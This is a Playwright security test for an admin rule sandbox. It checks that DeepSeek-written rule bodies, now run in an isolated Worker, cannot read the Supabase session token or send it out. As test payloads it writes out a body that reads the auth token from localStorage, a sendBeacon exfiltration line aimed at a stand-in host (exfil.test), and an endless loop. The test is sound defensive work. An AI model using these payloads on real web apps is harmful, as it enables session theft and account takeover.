/**
 * Admin rule sandbox (desktop): "Test Rule" on /admin/review and "Run preview"
 * on /admin/rules.
 *
 * Both buttons run a DeepSeek-written rule body. Until #74 they ran it with
 * `new Function` in the admin's own window, where supabase-js keeps the session
 * in localStorage, so a body that passed `isRuleBodySafe` could read the token
 * and send it out. They now run it in an opaque-origin Worker
 * (`lib/rule-sandbox.ts`). jsdom has no Worker, so only a real browser can
 * show the isolation holds.
 *
 * Supabase is mocked with page.route and no request reaches the database. The
 * mocked login hands out a session whose access token is SECRET.
 */
import { test, expect, type Page, type Route } from "@playwright/test";
import { isRuleBodySafe } from "@sg-today/rule-safety";

const SECRET = "e2e-admin-access-token-74";

const SAFE_BODY = "var m = text.match(/\\d{4}/); return { year: m[0] };";
// Reads the supabase-js session the way an injected body would.
const STEAL_BODY =
  "var key = Object.keys(localStorage).filter(function (k) { return /auth-token/.test(k); })[0];" +
  " return { stolen: localStorage.getItem(key) };";
// The payload from the PR #191 security review, verbatim.
const BEACON_BODY =
  'navigator.sendBeacon("https://exfil.test/beacon", localStorage.getItem(Object.keys(localStorage)[0])); return {};';
const LOOP_BODY = "while (true) {}";

const USER = {
  id: "e2e-admin",
  aud: "authenticated",
  role: "authenticated",
  email: "admin@e2e.test",
  app_metadata: {},
  user_metadata: {},
  created_at: "2026-01-01T00:00:00Z",
};

const EVENT = {
  id: "e2e-74",
  title: "Rule sandbox event",
  source: "sistic",
  source_url: null,
  raw_date_text: "Sat 3 Jan 2026, 8pm",
  start_time: "2026-01-03T12:00:00+00:00",
  end_time: null,
  review_status: "needs_review",
  is_recurring: false,
  deepseek_response: {
    extracted: { start_date: "2026-01-03", start_time: "20:00", end_date: null, end_time: null },
    is_reusable: true,
    confidence: 90,
    rule: { pattern_name: "e2e", regex_pattern: "\\d{4}", extract_function: SAFE_BODY },
  },
};

const RULE = {
  id: "e2e-rule",
  source: "sistic",
  pattern_name: "e2e_steal",
  regex_pattern: "\\d{4}",
  extract_logic: STEAL_BODY,
  example_input: "Sat 3 Jan 2026",
  priority: 5,
  is_active: true,
  auto_generated: true,
  created_at: "2026-01-01T00:00:00Z",
};

const CORS = {
  "access-control-allow-origin": "*",
  "access-control-allow-headers": "*",
  "access-control-allow-methods": "GET, POST, PATCH, DELETE, OPTIONS",
  "access-control-expose-headers": "content-range",
};

function reply(route: Route, json: unknown, headers: Record<string, string> = {}) {
  if (route.request().method() === "OPTIONS") {
    return route.fulfill({ status: 204, headers: CORS });
  }
  return route.fulfill({ json, headers: { ...CORS, ...headers } });
}

/** Mocks every Supabase call the admin pages make, and records any request to
 *  the exfil host. Later routes take precedence, so the catch-alls go first. */
async function mockBackend(page: Page): Promise<string[]> {
  const exfil: string[] = [];
  await page.route("https://exfil.test/**", (route) => {
    exfil.push(`${route.request().url()} ${route.request().postData() ?? ""}`);
    return route.fulfill({ status: 204 });
  });
  await page.route(/\/auth\/v1\//, (route) => {
    const url = route.request().url();
    if (url.includes("/token")) {
      return reply(route, {
        access_token: SECRET,
        token_type: "bearer",
        expires_in: 3600,
        expires_at: Math.floor(Date.now() / 1000) + 3600,
        refresh_token: "e2e-refresh",
        user: USER,
      });
    }
    return reply(route, USER);
  });
  await page.route(/\/rest\/v1\//, (route) => reply(route, []));
  await page.route(/\/rest\/v1\/events\?/, (route) => {
    const single = (route.request().headers()["accept"] ?? "").includes("vnd.pgrst.object");
    return reply(route, single ? EVENT : [EVENT], { "content-range": "0-0/1" });
  });
  await page.route(/\/rest\/v1\/date_format_rules\?/, (route) =>
    reply(route, [RULE], { "content-range": "0-0/1" }),
  );
  return exfil;
}

async function signIn(page: Page) {
  await page.goto("/admin/login");
  await page.locator('input[type="email"]').fill("admin@e2e.test");
  await page.locator('input[type="password"]').fill("e2e-password");
  await page.getByRole("button", { name: "Sign In" }).click();
  await page.waitForURL(/\/admin\/review/);
  // The session now sits in localStorage, where an injected body would look.
  expect(await page.evaluate(() => JSON.stringify({ ...localStorage }))).toContain(SECRET);
}

// ─────────────────────────────────────────────────────────────────────────────
// Group 1: rule bodies run where the admin session cannot be reached.
// - Every attack body passes isRuleBodySafe, so the sandbox, not the static
//   gate, is what stops it.
// - A normal rule still returns its result.
// - A body that never returns is cut off and the page keeps working.
// ─────────────────────────────────────────────────────────────────────────────
test.describe("admin rule sandbox", () => {
  test("Test Rule: no token read, no beacon, busy loop cut off, normal rule runs", async ({
    page,
  }) => {
    test.setTimeout(60_000);
    for (const body of [SAFE_BODY, STEAL_BODY, BEACON_BODY, LOOP_BODY]) {
      expect(isRuleBodySafe(body), body).toBe(true);
    }
    const exfil = await mockBackend(page);
    await signIn(page);

    await page.getByText("Rule sandbox event").click();
    const editor = page.locator("textarea");
    const output = page.locator("pre");

    // Consecutive steps print different outputs, so each wait below can only
    // be satisfied by the run it follows.
    async function run(body: string, expected: string | RegExp) {
      await editor.fill(body);
      await page.getByRole("button", { name: "Test Rule" }).click();
      await expect(output).toContainText(expected, { timeout: 10_000 });
      return JSON.parse((await output.textContent()) ?? "");
    }

    await test.step("a normal rule returns its result", async () => {
      expect(await run(SAFE_BODY, '"year"')).toEqual({ success: true, result: { year: "2026" } });
    });

    await test.step("a body cannot read the session token", async () => {
      expect((await run(STEAL_BODY, "localStorage is not defined")).success).toBe(false);
      await expect(output).not.toContainText(SECRET);
    });

    await test.step("a busy loop times out", async () => {
      expect(await run(LOOP_BODY, "timed out")).toEqual({
        success: false,
        error: "timed out after 2000 ms",
      });
    });

    // The reviewer's payload. The Worker has no localStorage, so the body
    // throws before sendBeacon is ever called.
    await test.step("the sendBeacon payload sends nothing", async () => {
      expect((await run(BEACON_BODY, "localStorage is not defined")).success).toBe(false);
      expect(exfil).toEqual([]);
    });

    await test.step("the page still runs a normal rule afterwards", async () => {
      expect((await run(SAFE_BODY, '"year"')).success).toBe(true);
    });
  });

  test("Run preview: a stored rule cannot read the session token", async ({ page }) => {
    test.setTimeout(60_000);
    await mockBackend(page);
    await signIn(page);

    await page.goto("/admin/rules");
    await page.getByRole("button", { name: /run preview/i }).click();
    await expect(page.getByText(/error: localStorage is not defined/)).toBeVisible();
    await expect(page.locator("body")).not.toContainText(SECRET);
  });
});
